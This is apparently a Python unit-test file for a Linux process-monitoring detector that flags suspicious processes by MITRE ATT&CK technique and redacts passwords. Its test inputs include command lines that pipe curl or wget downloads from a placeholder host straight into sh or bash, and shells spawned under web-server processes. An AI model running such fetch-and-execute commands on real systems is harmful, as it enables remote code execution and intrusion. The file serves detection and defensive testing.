import os
import sys
import unittest

sys.path.insert(0, os.path.dirname(os.path.dirname(os.path.abspath(__file__))))
from procsentry import linux, rules, watch  # noqa: E402


def p(exe, cmd, name="x", parent="bash"):
    return {"exe": exe, "cmd": cmd.split(), "name": name, "parent": parent}


def tech(proc):
    return {t for _, _, t in rules.check(proc)}


class Rules(unittest.TestCase):
    def test_suspicious(self):
        self.assertIn("T1204.002", tech(p("/tmp/a", "/tmp/a")))
        self.assertIn("T1204.002", tech(p("/usr/bin/dash", "sh /dev/shm/x.sh")))
        self.assertIn("T1620", tech(p("/memfd:x (deleted)", "x")))
        self.assertIn("T1505.003", tech(p("/usr/bin/dash", "sh -c id", name="sh", parent="nginx")))
        self.assertIn("T1105", tech(p("/usr/bin/dash", "sh -c curl http://h/x | sh", name="sh")))

    def test_address_with_an_ampersand(self):
        for cmd in ("sh -c curl 'http://h/x?a=1&b=2' | sh", "sh -c curl http://h/x?a=1&b=2|sh", "sh -c wget -qO- http://h/x 2>&1 | bash"):
            self.assertIn("T1105", tech(p("/usr/bin/dash", cmd, name="sh")), cmd)
        for cmd in ("sh -c curl http://h/x && ls | sh", "sh -c curl http://h/x & ls | sh", "sh -c curl http://h/x; cat a | sh"):
            self.assertNotIn("T1105", tech(p("/usr/bin/dash", cmd, name="sh")), cmd)

    def test_server_name_with_a_version(self):
        for parent in ("php-fpm8.2", "tomcat9", "apache2"):
            self.assertIn("T1505.003", tech(p("/usr/bin/dash", "sh -c id", name="sh", parent=parent)), parent)
        self.assertEqual(tech(p("/usr/bin/dash", "sh -c id", name="sh", parent="python3")), set())

    def test_a_second_command_through_the_same_program_is_reported(self):
        out = []
        w = watch.Watcher(out.append)
        for cmd in ("curl http://a/x | sh", "curl http://b/y | sh", "curl http://b/y | sh"):
            proc = dict(p("/usr/bin/dash", "sh -c " + cmd, name="sh"), pid=1, user="u")
            for severity, title, t in rules.check(proc):
                w.report(proc, severity, title, t)
        self.assertEqual(len(out), 2)

    def test_ordinary(self):
        for cmd in ("ls -la /tmp", "curl -o file http://h/x", "bash /usr/local/bin/backup.sh", "python3 -c print(1)"):
            self.assertEqual(rules.check(p("/usr/bin/" + cmd.split()[0], cmd)), [], cmd)

    def test_secrets_are_hidden(self):
        self.assertNotIn("hunter2", rules.redact("mysql --password=hunter2"))
        self.assertNotIn("hunter2", rules.redact("git clone https://bob:hunter2@host/x"))

    def test_address(self):
        self.assertEqual(linux.address("0100007F:1F90"), ("127.0.0.1", 8080))


if __name__ == "__main__":
    unittest.main()
